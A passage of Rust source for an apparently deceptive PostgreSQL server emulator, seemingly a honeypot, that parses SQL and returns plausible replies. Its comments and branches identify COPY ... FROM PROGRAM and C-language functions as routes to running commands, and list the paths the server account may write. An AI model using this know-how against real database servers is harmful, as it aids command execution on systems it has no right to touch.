            if failed && self.block == Block::Open {
                self.block = Block::Failed;
            }
            out.push(reply);
            if failed {
                break;
            }
        }
        if out.is_empty() {
            out.push(Reply::Empty);
        }
        out
    }

    /// An error found before a statement ran: it ends an open transaction all the same.
    pub fn fail(&mut self) {
        if self.block == Block::Open {
            self.block = Block::Failed;
        }
    }

    fn statement(&mut self, sql: &str, t: &[Token], params: &[Option<String>]) -> Read<Reply> {
        let word = |i: usize, w: &str| t.get(i).is_some_and(|t: &Token| t.is(w));
        let Some(first) = t.first() else {
            return Ok(Reply::Empty);
        };
        let verb = if first.is("(") {
            "select"
        } else {
            first.text.as_str()
        };
        if self.block == Block::Failed && !matches!(verb, "commit" | "end" | "rollback" | "abort") {
            return Err(failure(
                "25P02",
                "current transaction is aborted, commands ignored until end of transaction block",
            ));
        }
        Ok(match verb {
            "select" | "values" | "table" | "with" => {
                let (columns, rows) = self.select(sql, t, params, 0)?;
                let tag = format!("SELECT {}", rows.len());
                Reply::Rows { columns, rows, tag }
            }
            "show" => {
                let name: Vec<&str> = t[1..].iter().map(|t| t.text.as_str()).collect();
                let name = match name.join(" ").as_str() {
                    "" => return Err(syntax(t, 1, sql)),
                    "time zone" => "timezone".to_string(),
                    "transaction isolation level" => "transaction_isolation".to_string(),
                    name => name.to_string(),
                };
                let (columns, rows) = if name == "all" {
                    catalog(
                        &[("name", TEXT), ("setting", TEXT)],
                        SETTINGS.iter().map(|s| vec![s.0, s.1]).collect(),
                    )
                } else {
                    let found = SETTINGS.iter().find(|s| s.0 == name).ok_or_else(|| {
                        failure(
                            "42704",
                            format!("unrecognized configuration parameter \"{name}\""),
                        )
                    })?;
                    catalog(&[(&name, TEXT)], vec![vec![found.1]])
                };
                Reply::Rows {
                    columns,
                    rows,
                    tag: "SHOW".to_string(),
                }
            }
            "begin" | "start" => {
                let notice = (self.block == Block::Open)
                    .then(|| "there is already a transaction in progress".to_string());
                if self.block == Block::Idle {
                    self.before = Some(Box::new((
                        self.made.clone(),
                        self.gone.clone(),
                        self.own.clone(),
                        self.dropped.clone(),
                    )));
                }
                self.block = Block::Open;
                Reply::Done {
                    tag: if verb == "start" {
                        "START TRANSACTION"
                    } else {
                        "BEGIN"
                    }
                    .to_string(),
                    notice,
                }
            }
            "commit" | "end" | "rollback" | "abort" if !word(1, "to") => {
                let failed = self.block == Block::Failed;
                self.block = Block::Idle;
                self.cursors.clear();
                let before = self.before.take();
                done(if failed || matches!(verb, "rollback" | "abort") {
                    if let Some(before) = before {
                        (self.made, self.gone, self.own, self.dropped) = *before;
                        self.changes += 1;
                    }
                    "ROLLBACK"
                } else {
                    "COMMIT"
                })
            }
            "set" | "reset" | "savepoint" | "release" | "rollback" | "vacuum" | "analyze"
            | "checkpoint" | "listen" | "notify" | "unlisten" | "comment" | "do" | "call"
            | "grant" | "revoke" | "cluster" | "load" => done(verb.to_ascii_uppercase()),
            "prepare" => {
                let (_, name, next) = self.target(sql, t, 1)?;
                let query = next_at_top(t, next, |t| t.is("as")) + 1;
                let (Some(first), Some(last)) = (t.get(query), t.last()) else {
                    return Err(syntax(t, query, sql));
                };
                let text = sql.get(first.from..last.to).unwrap_or_default();
                self.prepared.retain(|p| p.0 != name);
                if self.prepared.len() < MAX_TABLES && self.added + text.len() <= MAX_ADDED {
                    self.added += text.len();
                    self.prepared.push((name, text.to_string()));
                }
                done("PREPARE")
            }
            "execute" => {
                let (_, name, next) = self.target(sql, t, 1)?;
                let mut given = Vec::new();
                if t.get(next).is_some_and(|t| t.is("(")) {
                    let scope = Scope {
                        columns: &[],
                        row: None,
                        joined: false,
                        params,
                    };
                    let mut read = self.expression(sql, t, next + 1, &scope, 0);
                    loop {
                        given.push(read.expr(1)?.v);
                        if !read.take(",") {
                            break;
                        }
                    }
                    read.need(")")?;
                }
                let Some((_, text)) = self.prepared.iter().find(|p| p.0 == name).cloned() else {
                    return Err(failure(
                        "26000",
                        format!("prepared statement \"{name}\" does not exist"),
                    ));
                };
                let t = tokens(&text);
                // One that executes another would only ever go round.
                if t.first()
                    .is_some_and(|t| t.is("execute") || t.is("prepare"))
                {
                    return Err(syntax(&t, 0, &text));
                }
                self.statement(&text, &t, &given)
                    .map_err(|e| Failure { at: None, ..e })?
            }
            "declare" => {
                let (_, name, next) = self.target(sql, t, 1)?;
                let query = next_at_top(t, next, |t| t.is("for")) + 1;
                let (columns, rows) = self.select(sql, t.get(query..).unwrap_or(&[]), params, 0)?;
                if self.block == Block::Idle {
                    return Err(failure(
                        "25P01",
                        "DECLARE CURSOR can only be used in transaction blocks",
                    ));
                }
                self.cursors.retain(|c| c.0 != name);
                if self.cursors.len() >= MAX_CURSORS {
                    self.cursors.remove(0);
                }
                self.cursors.push((name, columns, rows));
                done("DECLARE CURSOR")
            }
            "fetch" => {
                // FETCH [FORWARD] [n | ALL | NEXT] [FROM | IN] name
                let name = t.last().map_or("", |t| t.text.as_str());
                let count = match t[1..].iter().find(|t| t.kind == Kind::Number) {
                    Some(n) => n.text.parse().unwrap_or(usize::MAX),
                    None if t.iter().any(|t| t.is("all")) => usize::MAX,
                    None => 1,
                };
                let Some(cursor) = self.cursors.iter_mut().find(|c| c.0 == name) else {
                    return Err(failure(
                        "34000",
                        format!("cursor \"{name}\" does not exist"),
                    ));
                };
                let rows: Vec<Row> = cursor.2.drain(..count.min(cursor.2.len())).collect();
                Reply::Rows {
                    columns: cursor.1.clone(),
                    tag: format!("FETCH {}", rows.len()),
                    rows,
                }
            }
            "close" => {
                self.cursors
                    .retain(|c| Some(&c.0) != t.get(1).map(|t| &t.text));
                done("CLOSE CURSOR")
            }
            "deallocate" => {
                self.prepared.clear();
                done("DEALLOCATE")
            }
            "discard" => done("DISCARD ALL"),
            "lock" => done("LOCK TABLE"),
            "explain" => Reply::Rows {
                columns: vec![column("QUERY PLAN", TEXT)],
                rows: vec![vec![some(
                    "Seq Scan  (cost=0.00..11.45 rows=45 width=1048)",
                )]],
                tag: "EXPLAIN".to_string(),
            },
            "create" | "drop" | "alter" => {
                self.changes += 1;
                self.define(sql, t, params, verb)?
            }
            "insert" | "update" | "delete" | "truncate" => self.change(sql, t, params, verb)?,
            "copy" => self.copy(sql, t, params)?,
            _ => return Err(syntax(t, 0, sql)),
        })
    }

    /// `[schema.]name` at `at`, and the token after it.
    fn target(&self, sql: &str, t: &[Token], at: usize) -> Read<(Option<String>, String, usize)> {
        let name = |i: usize| {
            t.get(i)
                .filter(|t| t.names())
                .map(|t| t.text.clone())
                .ok_or_else(|| syntax(t, i, sql))
        };
        let first = name(at)?;
        if t.get(at + 1).is_some_and(|t| t.is(".")) {
            return Ok((Some(first), name(at + 2)?, at + 3));
        }
        Ok((None, first, at + 1))
    }

    /// This connection's own copy of a table, to change. `None` when it may keep no more.
    fn own(&mut self, name: &str) -> Option<&mut Table> {
        let mine = |t: &Table, database: &str| t.name == name && t.database == database;
        if !self.own.iter().any(|t| mine(t, &self.database)) && self.own.len() < MAX_TABLES {
            let copy = self.tables().into_iter().find(|t| t.name == name)?;
            self.own.push(copy);
        }
        self.changes += 1;
        let database = self.database.clone();
        self.own.iter_mut().find(|t| mine(t, &database))
    }

    fn missing(name: &str, at: usize) -> Failure {
        failure("42P01", format!("relation \"{name}\" does not exist")).at(at)
    }

    fn define(
        &mut self,
        sql: &str,
        t: &[Token],
        params: &[Option<String>],
        verb: &str,
    ) -> Read<Reply> {
        // CREATE [OR REPLACE] [TEMP|UNLOGGED|UNIQUE] <what> [IF [NOT] EXISTS] <name>
        let mut at = 1;
        while t.get(at).is_some_and(|t| {
            [
                "or",
                "replace",
                "temp",
                "temporary",
                "unlogged",
                "global",
                "local",
                "unique",
                "trusted",
            ]
            .contains(&t.text.as_str())
        }) {
            at += 1;
        }
        let what = t
            .get(at)
            .map(|t| t.text.clone())
            .ok_or_else(|| syntax(t, at, sql))?;
        at += 1;
        let lenient = t.get(at).is_some_and(|t| t.is("if"));
        while t
            .get(at)
            .is_some_and(|t| t.is("if") || t.is("not") || t.is("exists"))
        {
            at += 1;
        }
        let tag = format!("{verb} {what}").to_ascii_uppercase();
        let skip = |text: String| Reply::Done {
            tag: tag.clone(),
            notice: Some(text),
        };
        match (verb, what.as_str()) {
            ("create", "database") => {
                let (_, name, _) = self.target(sql, t, at)?;
                if self.databases().contains(&name) {
                    return Err(failure(
                        "42P04",
                        format!("database \"{name}\" already exists"),
                    ));
                }
                self.gone.retain(|d| *d != name);
                if self.made.len() < MAX_TABLES {
                    self.made.push(name);
                }
            }
            ("drop", "database") => {
                let (_, name, _) = self.target(sql, t, at)?;
                if name == self.database {
                    return Err(failure("55006", "cannot drop the currently open database"));
                }
                if !self.databases().contains(&name) {
                    let text = format!("database \"{name}\" does not exist");
                    return if lenient {
                        Ok(skip(text + ", skipping"))
                    } else {
                        Err(failure("3D000", text))
                    };
                }
                if name.starts_with("template") {
                    return Err(failure("42809", "cannot drop a template database"));
                }
                self.made.retain(|d| *d != name);
                self.own.retain(|t| t.database != name);
                if self.gone.len() < MAX_TABLES {
                    self.gone.push(name);
                }
            }
            ("create", "table") => {
                let (_, name, next) = self.target(sql, t, at)?;
                if self.tables().iter().any(|t| t.name == name) {
                    let text = format!("relation \"{name}\" already exists");
                    return if lenient {
                        Ok(skip(text + ", skipping"))
                    } else {
                        Err(failure("42P07", text))
                    };
                }
                let mut table = Table {
                    database: self.database.clone(),
                    name: name.clone(),
                    columns: Vec::new(),
                    rows: Vec::new(),
                };
                let mut answer = done(&*tag);
                if t.get(next).is_some_and(|t| t.is("as")) {
                    let (columns, rows) = self.select(sql, &t[next + 1..], params, 0)?;
                    answer = done(format!("SELECT {}", rows.len()));
                    (table.columns, table.rows) = (columns, rows);
                } else if t.get(next).is_some_and(|t| t.is("(")) {
                    let end = past_bracket(t, next).saturating_sub(1).max(next + 1);
                    let mut i = next + 1;
                    while i < end {
                        let stop = next_at_top(&t[..end], i, |t| t.is(","));
                        let constraint = ["primary", "constraint", "unique", "foreign", "check"]
                            .iter()
                            .any(|w| t[i].is(w));
                        if !constraint && table.columns.len() < MAX_COLUMNS {
                            if !t[i].names() || i + 1 >= stop {
                                return Err(syntax(t, i + usize::from(t[i].names()), sql));
                            }
                            let scope = Scope {
                                columns: &[],
                                row: None,
                                joined: false,
                                params,
                            };
                            let mut read = self.expression(sql, &t[..stop], i + 1, &scope, 0);
                            table.columns.push(column(&*t[i].text, read.type_at()?));
                        }
                        i = stop + 1;
                    }
                } else {
                    return Err(syntax(t, next, sql));
                }
                self.dropped.retain(|d| *d != name);
                let size: usize = table.rows.iter().flatten().flatten().map(String::len).sum();
                if self.own.len() < MAX_TABLES && self.added + size <= MAX_ADDED {
                    self.added += size;
                    self.own.push(table);
                }
                return Ok(answer);
            }
            ("drop", "table") => {
                let mut notice = None;
                while at < t.len() {
                    let (_, name, next) = self.target(sql, t, at)?;
                    if self.tables().iter().any(|t| t.name == name) {
                        let database = self.database.clone();
                        self.own
                            .retain(|t| t.name != name || t.database != database);
                        if self.database == DATABASE && self.dropped.len() < MAX_TABLES {
                            self.dropped.push(name);
                        }
                    } else if lenient {
                        notice = Some(format!("table \"{name}\" does not exist, skipping"));
                    } else {
                        return Err(failure("42P01", format!("table \"{name}\" does not exist")));
                    }
                    if !t.get(next).is_some_and(|t| t.is(",")) {
                        break;
                    }
                    at = next + 1;
                }
                return Ok(Reply::Done { tag, notice });
            }
            ("drop", "schema") => {
                // DROP SCHEMA public CASCADE empties the database.
                self.own.retain(|t| t.database != self.database);
                if self.database == DATABASE {
                    self.dropped = ["orders", "settings", "users"].map(String::from).to_vec();
                }
            }
            ("create", "function") => {
                // A function in C is the other way to run a command: its library is not there.
                let c = t
                    .windows(2)
                    .any(|w| w[0].is("language") && w[1].text.eq_ignore_ascii_case("c"));
                if let Some(library) = t.iter().find(|t| c && t.kind == Kind::Text) {
                    return Err(failure(
                        "58P01",
                        format!(
                            "could not access file \"{}\": No such file or directory",
                            library.text
                        ),
                    ));
                }
            }
            ("alter", "system") => return Ok(done("ALTER SYSTEM")),
            // CREATE USER and ALTER USER answer as the ROLE statements they are.
            (_, "user") => {
                return Ok(done(format!("{verb} role").to_ascii_uppercase()));
            }
            _ => {}
        }
        Ok(done(tag))
    }

    fn expression<'a>(
        &'a self,
        sql: &'a str,
        t: &'a [Token],
        at: usize,
        scope: &'a Scope<'a>,
        depth: usize,
    ) -> Expr<'a> {
        Expr {
            s: self,
            sql,
            t,
            at,
            depth,
            scope,
            label: None,
        }
    }

    /// The rows of `rows` for which the `WHERE` at `at` holds, by index.
    fn keep(
        &self,
        sql: &str,
        t: &[Token],
        at: Option<usize>,
        (columns, rows, joined): (&[Column], &[Row], bool),
        params: &[Option<String>],
        depth: usize,
    ) -> Read<Vec<usize>> {
        let Some(at) = at else {
            return Ok((0..rows.len()).collect());
        };
        let mut kept = Vec::new();
        // With no rows the condition is still read once, for its errors.
        for i in 0..rows.len().max(1) {
            let scope = Scope {
                columns,
                row: rows.get(i),
                joined,
                params,
            };
            let mut read = self.expression(sql, t, at, &scope, depth);
            let holds = read.expr(1)?.keeps();
            if read.at < t.len() {
                return Err(syntax(t, read.at, sql));
            }
            if holds && i < rows.len() {
                kept.push(i);
            }
        }
        Ok(kept)
    }

    fn change(
        &mut self,
        sql: &str,
        t: &[Token],
        params: &[Option<String>],
        verb: &str,
    ) -> Read<Reply> {
        let mut at = 1;
        while t
            .get(at)
            .is_some_and(|t| t.is("into") || t.is("from") || t.is("table") || t.is("only"))
        {
            at += 1;
        }
        let (schema, name, mut next) = self.target(sql, t, at)?;
        let Some((columns, rows)) = self.relation(schema.as_deref(), &name) else {
            return Err(Self::missing(&name, t[at].from));
        };
        let catalog = !self.tables().iter().any(|t| t.name == name);
        if verb == "truncate" {
            if let Some(own) = self.own(&name) {
                own.rows.clear();
            }
            return Ok(done("TRUNCATE TABLE"));
        }
        if verb == "insert" {
            let mut into: Vec<usize> = (0..columns.len()).collect();
            if t.get(next).is_some_and(|t| t.is("("))
                && !t.get(next + 1).is_some_and(|t| t.is("select"))
            {
                let end = past_bracket(t, next);
                if !catalog {
                    into.clear();
                    for name in t[next + 1..end.max(next + 2) - 1]
                        .iter()
                        .filter(|t| t.names())
                    {
                        into.push(
                            columns
                                .iter()
                                .position(|c| c.name == name.text)
                                .ok_or_else(|| {
                                    failure(
                                        "42703",
                                        format!(
                                            "column \"{}\" of relation \"{}\" does not exist",
                                            name.text, t[at].text
                                        ),
                                    )
                                    .at(name.from)
                                })?,
                        );
                    }
                }
                next = end;
            }
            let stop = next_at_top(t, next, |t| t.is("returning") || t.is("on"));
            let (_, new) = self.select(sql, &t[next..stop], params, 0)?;
            let count = new.len();
            if catalog {
                return Ok(done(format!("INSERT 0 {count}")));
            }
            if new.iter().any(|r| r.len() > into.len()) {
                return Err(failure(
                    "42601",
                    "INSERT has more expressions than target columns",
                ));
            }
            let size: usize = new.iter().flatten().flatten().map(String::len).sum();
            if self.added + size <= MAX_ADDED {
                self.added += size + 32 * count;
                if let Some(own) = self.own(&name) {
                    for given in new {
                        let mut row: Row = vec![None; columns.len()];
                        // A key nobody gave counts on from the last.
                        if columns.first().is_some_and(|c| c.name == "id") {
                            let last = own
                                .rows
                                .iter()
                                .filter_map(|r| r.first()?.as_deref()?.parse::<i64>().ok())
                                .max();
                            row[0] = Some(last.unwrap_or(0).saturating_add(1).to_string());
                        }
                        for (value, column) in given.into_iter().zip(&into) {
                            row[*column] = value;
                        }
                        own.rows.push(row);
                    }
                }
            }
            return Ok(done(format!("INSERT 0 {count}")));
        }
        // UPDATE t SET a = 1 [WHERE ...], DELETE FROM t [WHERE ...]
        let condition = next_at_top(t, next, |t| t.is("where"));
        let stop = next_at_top(t, condition, |t| t.is("returning"));
        let kept = self.keep(
            sql,
            &t[..stop],
            (condition < stop).then_some(condition + 1),
            (&columns, &rows, false),
            params,
            0,
        )?;
        let count = kept.len();
        if verb == "delete" {
            if let Some(own) = self.own(&name) {
                let mut i = 0;
                own.rows.retain(|_| {
                    i += 1;
                    kept.binary_search(&(i - 1)).is_err()
                });
            }
            return Ok(done(format!("DELETE {count}")));
        }
        let set = next_at_top(t, next, |t| t.is("set"));
        if set >= condition {
            return Err(syntax(t, next, sql));
        }
        let mut changed = Vec::new();
        for &i in kept.iter().chain(rows.is_empty().then_some(&0)) {
            let mut at = set + 1;
            loop {
                let column = t
                    .get(at)
                    .and_then(|name| columns.iter().position(|c| c.name == name.text));
                let Some(column) = column else {
                    return Err(match t.get(at) {
                        Some(n) if n.names() => failure(
                            "42703",
                            format!(
                                "column \"{}\" of relation \"{name}\" does not exist",
                                n.text
                            ),
                        )
                        .at(n.from),
                        _ => syntax(t, at, sql),
                    });
                };
                if !t.get(at + 1).is_some_and(|t| t.is("=")) {
                    return Err(syntax(t, at + 1, sql));
                }
                let scope = Scope {
                    columns: &columns,
                    row: rows.get(i),
                    joined: false,
                    params,
                };
                let mut read = self.expression(sql, &t[..condition], at + 2, &scope, 0);
                let value = read.expr(1)?.v;
                at = read.at;
                changed.push((i, column, value));
                if !t.get(at).is_some_and(|t| t.is(",")) {
                    break;
                }
                at += 1;
            }
            if at < condition {
                return Err(syntax(t, at, sql));
            }
        }
        let size: usize = changed
            .iter()
            .filter_map(|c| c.2.as_ref())
            .map(String::len)
            .sum();
        if self.added + size <= MAX_ADDED {
            self.added += size;
            if let Some(own) = self.own(&name) {
                for (row, column, value) in changed {
                    if let Some(cell) = own.rows.get_mut(row).and_then(|r| r.get_mut(column)) {
                        *cell = value;
                    }
                }
            }
        }
        Ok(done(format!("UPDATE {count}")))
    }

    fn copy(&mut self, sql: &str, t: &[Token], params: &[Option<String>]) -> Read<Reply> {
        // COPY <table [(columns)] | (query)> <FROM|TO> <STDIN|STDOUT|PROGRAM 'x'|'file'>
        let (columns, rows, name, next) = if t.get(1).is_some_and(|t| t.is("(")) {
            let end = past_bracket(t, 1);
            let inner = &t[2..end.saturating_sub(1).max(2)];
            let (columns, rows) = self.select(sql, inner, params, 0)?;
            (columns, rows, None, end)
        } else {
            let (schema, name, mut next) = self.target(sql, t, 1)?;
            let (columns, rows) = self
                .relation(schema.as_deref(), &name)
                .ok_or_else(|| Self::missing(&name, t[1].from))?;
            if t.get(next).is_some_and(|t| t.is("(")) {
                next = past_bracket(t, next);
            }
            (columns, rows, Some(name), next)
        };
        let from = match t.get(next) {
            Some(t) if t.is("from") && name.is_some() => true,
            Some(t) if t.is("to") => false,
            _ => return Err(syntax(t, next, sql)),
        };
        let place = t.get(next + 1).ok_or_else(|| syntax(t, next + 1, sql))?;
        let (command, path) = match (place.is("program"), t.get(next + 2)) {
            (true, Some(c)) if c.kind == Kind::Text => (Some(c.text.as_str()), None),
            (true, _) => return Err(syntax(t, next + 2, sql)),
            (false, _) => (
                None,
                (place.kind == Kind::Text).then_some(place.text.as_str()),
            ),
        };
        if !from {
            return Ok(match (command, path) {
                (Some(_), _) => done(format!("COPY {}", rows.len())),
                (None, Some(path)) => {
                    if !path.starts_with('/') {
                        return Err(failure(
                            "42602",
                            "relative path not allowed for COPY to file",
                        ));
                    }
                    // What the server's own account may write.
                    if !["/tmp/", "/var/tmp/", "/dev/shm/", "/var/lib/postgresql/"]
                        .iter()
                        .any(|d| path.starts_with(d))
                    {
                        return Err(failure(
                            "42501",
                            format!(
                                "could not open file \"{path}\" for writing: Permission denied"
                            ),
                        ));
                    }
                    done(format!("COPY {}", rows.len()))
                }
                _ if place.is("stdout") => Reply::CopyOut {
                    columns: columns.len(),
                    rows,
                },
                _ => return Err(syntax(t, next + 1, sql)),
            });
        }
        let new: Vec<Row> = match (command, path) {
            (Some(command), _) => program(command),
            (None, Some(path)) => self
                .file(path)?
                .lines()
                .take(1_000)
                .map(|l| vec![some(l)])
                .collect(),
            _ if place.is("stdin") => {
                return Ok(Reply::CopyIn {
                    table: name.unwrap_or_default(),
                    columns: columns.len(),
                });
            }
            _ => return Err(syntax(t, next + 1, sql)),
        };
        let count = new.len();
        self.fill(&name.unwrap_or_default(), new);
        Ok(done(format!("COPY {count}")))
    }

    /// Add rows to a table, while there is room for them.
    fn fill(&mut self, name: &str, new: Vec<Row>) {
        let size: usize = new.iter().flatten().flatten().map(|v| v.len() + 32).sum();
        if self.added + size <= MAX_ADDED {
            self.added += size;
            if let Some(own) = self.own(name) {
                let width = own.columns.len();
                own.rows.extend(new.into_iter().map(|mut r| {
                    r.resize(width, None);
                    r
                }));
            }
        }
    }

    /// The rows a client sent for `COPY table FROM STDIN`, and how many there were.
    pub fn copied(&mut self, table: &str, text: &str) -> usize {
        let new: Vec<Row> = text
            .lines()
            .take_while(|l| *l != "\\.")
            .map(|l| {
                l.split('\t')
                    .map(|c| (c != "\\N").then(|| c.to_string()))
                    .collect()
            })
            .collect();
        let count = new.len();
        self.fill(table, new);
        count
    }

    /// A query: its columns and rows.
    fn select(
        &self,
        sql: &str,
        t: &[Token],
        params: &[Option<String>],
        depth: usize,
    ) -> Read<(Vec<Column>, Vec<Row>)> {
        if depth >= MAX_DEPTH {
            return Err(failure("54001", "stack depth limit exceeded"));
        }
        let set = |t: &Token| t.is("union") || t.is("except") || t.is("intersect");
        let end = next_at_top(t, 0, set);
        let (columns, mut rows) = self.one_select(sql, &t[..end], params, depth + 1)?;
        if end < t.len() {
            let all = t.get(end + 1).is_some_and(|t| t.is("all"));
            let rest =
                end + 1 + usize::from(all || t.get(end + 1).is_some_and(|t| t.is("distinct")));
            let (more, other) = self.select(sql, &t[rest.min(t.len())..], params, depth + 1)?;
            if more.len() != columns.len() {
                let verb = t[end].text.to_uppercase();
                return Err(failure(
                    "42601",
                    format!("each {verb} query must have the same number of columns"),
                )
                .at(t.get(rest + 1).map_or(sql.len(), |t| t.from)));
            }
            match t[end].text.as_str() {
                "union" => rows.extend(other),
                "except" => rows.retain(|r| !other.contains(r)),
                _ => rows.retain(|r| other.contains(r)),
            }
            if !all {
                unique(&mut rows);
            }
        }
        Ok((columns, rows))
    }

    fn one_select(
        &self,
        sql: &str,
        t: &[Token],
        params: &[Option<String>],
        depth: usize,
    ) -> Read<(Vec<Column>, Vec<Row>)> {
        let Some(first) = t.first() else {
            return Err(syntax(t, 0, sql));
        };
        if t.len() > 1 && first.is("(") && past_bracket(t, 0) == t.len() {
            return self.select(sql, &t[1..t.len() - 1], params, depth);
        }
        let bare = Scope {
            columns: &[],
            row: None,
            joined: false,
            params,
        };
        match first.text.as_str() {
            "with" => {
                // Each named query becomes a table of a copy of this session. One that reads
                // itself has nothing to start from here, and is empty.
                let mut inner = self.clone();
                let mut at = 1 + usize::from(t.get(1).is_some_and(|t| t.is("recursive")));
                loop {
                    let (_, name, next) = self.target(sql, t, at)?;
                    let open = next_at_top(t, next, |t| t.is("as"));
                    let open = (open..t.len()).find(|&i| t[i].is("(")).unwrap_or(t.len());
                    let end = past_bracket(t, open);
                    let query = t.get(open + 1..end.saturating_sub(1)).unwrap_or(&[]);
                    let (columns, rows) = match inner.select(sql, query, params, depth) {
                        Err(e) if e.text == format!("relation \"{name}\" does not exist") => {
                            Default::default()
                        }
                        read => read?,
                    };
                    inner.own.push(Table {
                        database: self.database.clone(),
                        name,
                        columns,
                        rows,
                    });
                    if inner.own.len() > 2 * MAX_TABLES {
                        return Err(failure("54001", "stack depth limit exceeded"));
                    }
                    at = end + 1;
                    if !t.get(end).is_some_and(|t| t.is(",")) {
                        return inner.select(sql, t.get(end..).unwrap_or(&[]), params, depth);
                    }
                }
            }
            "table" => {
                let (schema, name, _) = self.target(sql, t, 1)?;
                let (columns, rows) = self
                    .relation(schema.as_deref(), &name)
                    .ok_or_else(|| Self::missing(&name, t[1].from))?;
                return Ok((columns, rows));
            }
            "values" => {
                let mut rows: Vec<Row> = Vec::new();
                let mut columns = Vec::new();
                let mut at = 1;
                loop {
                    if !t.get(at).is_some_and(|t| t.is("(")) {
                        return Err(syntax(t, at, sql));
                    }
                    let mut read = self.expression(sql, t, at + 1, &bare, depth);
                    let mut row = Vec::new();
                    loop {
                        if read.take("default") {
                            row.push(None);
                        } else {
                            let v = read.expr(1)?;
                            if rows.is_empty() {
                                let kind = if v.kind == UNKNOWN { TEXT } else { v.kind };
                                columns.push(column(format!("column{}", row.len() + 1), kind));
                            }
                            row.push(v.v);
                        }
                        if !read.take(",") {
                            break;
                        }
                    }
                    read.need(")")?;
                    at = read.at;
                    rows.push(row);
                    match t.get(at) {
                        None => return Ok((columns, rows)),
                        Some(t) if t.is(",") => at += 1,
                        _ => return Err(syntax(t, at, sql)),
                    }
                }
            }
            "select" => {}
            _ => return Err(syntax(t, 0, sql)),
        }

        // Where each clause starts, in the order they must come.
        let clause = |t: &Token| t.kind == Kind::Word && CLAUSES.contains(&t.text.as_str());
        let mut marks: Vec<(&str, usize)> = Vec::new();
        let list_end = next_at_top(t, 1, clause);
        let mut i = list_end;
        while i < t.len() {
            marks.push((t[i].text.as_str(), i + 1));
            i = next_at_top(t, i + 1, clause);
        }
        // A clause's tokens, as `t` cut where it ends, so offsets stay the statement's.
        let part = |name: &str| {
            marks.iter().position(|m| m.0 == name).map(|n| {
                let end = marks.get(n + 1).map_or(t.len(), |m| m.1 - 1);
                (marks[n].1, &t[..end])
            })
        };

        let mut joined = false;
        let (columns, mut rows) = match part("from") {
            Some((at, t)) => {
                let (columns, rows, next) = self.source(sql, t, at, params, depth)?;
                let mut next = next;
                if t.get(next).is_some_and(|t| t.is("as")) {
                    next += 1;
                }
                if t.get(next)
                    .is_some_and(|t| t.names() && !JOINS.contains(&t.text.as_str()))
                {
                    next += 1;
                    if t.get(next).is_some_and(|t| t.is("(")) {
                        next = past_bracket(t, next);
                    }
                }
                joined = next < t.len();
                if joined && !JOINS.iter().any(|j| t[next].is(j)) {
                    return Err(syntax(t, next, sql));
                }
                // A plain join to a catalog with nothing in it leaves nothing.
                let empty = (next..t.len()).any(|i| {
                    BARE.contains(&t[i].text.as_str())
                        && !t[next..i]
                            .iter()
                            .rev()
                            .take_while(|t| !t.is(","))
                            .any(|t| t.is("left"))
                });
                (columns, if empty { Vec::new() } else { rows })
            }
            None => (Vec::new(), vec![Vec::new()]),
        };
        // A catalog that is not modelled has no columns to check a name against.
        let joined = joined || (columns.is_empty() && list_end < t.len());
        let given = part("where");
        let kept = self.keep(
            sql,
            given.map_or(&[], |g| g.1),
            given.map(|g| g.0),
            (&columns, &rows, joined),
            params,
            depth,
        )?;
        rows = kept
            .into_iter()
            .map(|i| std::mem::take(&mut rows[i]))
            .collect();

        // The select list.
        let mut at = 1;
        let mut distinct = false;
        if t.get(at).is_some_and(|t| t.is("distinct") || t.is("all")) {
            distinct = t[at].is("distinct");
            at += 1;
            if t.get(at).is_some_and(|t| t.is("on")) {
                at = past_bracket(t, at + 1);
            }
        }
        let mut items: Vec<usize> = Vec::new();
        let list = &t[..list_end];
        while at < list.len() {
            items.push(at);
            at = next_at_top(list, at, |t| t.is(",")) + 1;
        }
        if at == list.len() && !items.is_empty() {
            return Err(syntax(t, at, sql));
        }
        if items.len() > MAX_COLUMNS {
            return Err(failure(
                "54011",
                "target lists can have at most 1664 entries",
            ));
        }

        // One group for an aggregate without GROUP BY, one a key with it, else one a row.
        let adds = |i: &usize| {
            list.get(i + 1).is_some_and(|t| t.is("("))
                && ["count", "min", "max", "sum", "avg", "string_agg"]
                    .contains(&list[*i].text.as_str())
        };
        let aggregate = items.iter().any(adds);
        let groups: Vec<Vec<Row>> = if let Some((at, t)) = part("group") {
            let mut groups: Vec<(Row, Vec<Row>)> = Vec::new();
            let start = at + usize::from(t.get(at).is_some_and(|t| t.is("by")));
            for row in rows {
                let scope = Scope {
                    columns: &columns,
                    row: Some(&row),
                    joined,
                    params,
                };
                let mut key = Vec::new();
                let mut read = self.expression(sql, t, start, &scope, depth);
                loop {
                    // GROUP BY 1 is the first item of the list.
                    let number = t
                        .get(read.at)
                        .filter(|t| t.kind == Kind::Number)
                        .and_then(|t| t.text.parse::<usize>().ok())
                        .and_then(|n| items.get(n.checked_sub(1)?));
                    if let Some(&item) = number {
                        read.at += 1;
                        key.push(self.expression(sql, list, item, &scope, depth).expr(1)?.v);
                    } else {
                        key.push(read.expr(1)?.v);
                    }
                    if !read.take(",") {
                        break;
                    }
                }
                match groups.iter_mut().find(|g| g.0 == key) {
                    Some(group) => group.1.push(row),
                    None => groups.push((key, vec![row])),
                }
            }
            groups.into_iter().map(|g| g.1).collect()
        } else if aggregate {
            vec![rows]
        } else {
            rows.into_iter().map(|r| vec![r]).collect()
        };

        let order = part("order");
        let mut names: Vec<Column> = Vec::new();
        let mut out: Vec<(Vec<Option<String>>, Row)> = Vec::new();
        let mut size = 0;
        // With no rows the list is still read once, for its names, types and errors.
        for n in 0..groups.len().max(1) {
            let empty = Vec::new();
            let group = groups.get(n).unwrap_or(&empty);
            let scope = Scope {
                columns: &columns,
                row: group.first(),
                joined,
                params,
            };
            let mut row = Row::new();
            let mut heads = Vec::new();
            for &item in &items {
                let star = [item, item + 2].into_iter().find(|&i| {
                    list.get(i).is_some_and(|t| t.is("*")) && (i == item || list[i - 1].is("."))
                });
                if let Some(star) = star {
                    if list_end == t.len() {
                        return Err(failure(
                            "42601",
                            "SELECT * with no tables specified is not valid",
                        )
                        .at(list[star].from));
                    }
                    for (i, c) in columns.iter().enumerate().filter(|c| !c.1.hidden) {
                        heads.push(c.clone());
                        row.push(scope.row.and_then(|r| r.get(i).cloned()).flatten());
                    }
                    continue;
                }
                let mut read = self.expression(sql, list, item, &scope, depth);
                let mut value = read.expr(1)?;
                if adds(&item) && read.label.is_some() {
                    value = self.total(sql, list, item, group, &scope, depth)?;
                }
                let mut name = read.label.take().unwrap_or("?column?".to_string());
                let mut at = read.at;
                if list.get(at).is_some_and(|t| t.is("as")) {
                    at += 1;
